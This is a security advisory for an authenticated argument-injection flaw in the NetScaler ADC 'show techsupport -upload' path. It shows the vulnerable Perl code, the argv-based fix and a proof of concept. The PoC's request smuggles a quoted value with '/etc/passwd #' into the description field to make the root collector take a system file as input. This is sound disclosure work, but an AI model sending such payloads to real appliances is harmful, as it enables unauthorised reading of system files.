# NS-2026-P1 — `techsupport -description` argument injection

**Fixed in:** NetScaler ADC **14.1-73.64.nc**; verified on **14.1-73.66.nc** (2026-12-09)  
**Earlier build:** 14.1-73.46.nc and earlier  
**Severity:** 5.4 Medium (authenticated management user)  
**Component:** `show techsupport -upload` → `/netscaler/showtechsupport.pl` → root `collector_upload.pl`

## Summary

On the old build, the `-description` value was interpolated into a root `system()` command:

```perl
$upload_args .= " -description \"$description\"" if ($description);
my $ec = system("/netscaler/collector_upload.pl $upload_args $upload_file") >> 8;
```

A restricted management user could close the quote and use `#` to comment out the real archive path,
substituting an arbitrary local path as the collector's input.

73.66 passes the description as an argv element instead:

```perl
push @upload_cmd, '-description', $description if ($description);
```

No shell interpolation occurs, and `/var/tmp/tech_out` shows the legitimate archive path.

## PoC

Requires an authorized management account and HTTP NITRO access.

```powershell
powershell.exe -NoProfile -ExecutionPolicy Bypass `
  -File .\poc\p1_techsupport_injection.ps1 `
  -Target 192.168.2.99 -User nsroot -Pass '<password>' -Acknowledge
```

The script sends:

```text
GET /nitro/v1/config/techsupport?args=upload:true,casenumber:POC,description:poc" /etc/passwd #
```

Check on the appliance:

```sh
grep 'Upload of collector archive' /var/tmp/tech_out
```

- **Vulnerable:** the path is replaced by `/etc/passwd`.
- **Fixed:** the legitimate `collector_*.tar.gz` path is used.

The request may return HTTP 599 while the server-side collection runs; that is expected.

## Notes

- Authenticated management access is required; this is not a pre-auth issue.
- No command execution was demonstrated, only argument/input-path substitution.
- Use `-Acknowledge`; the script also requires it.
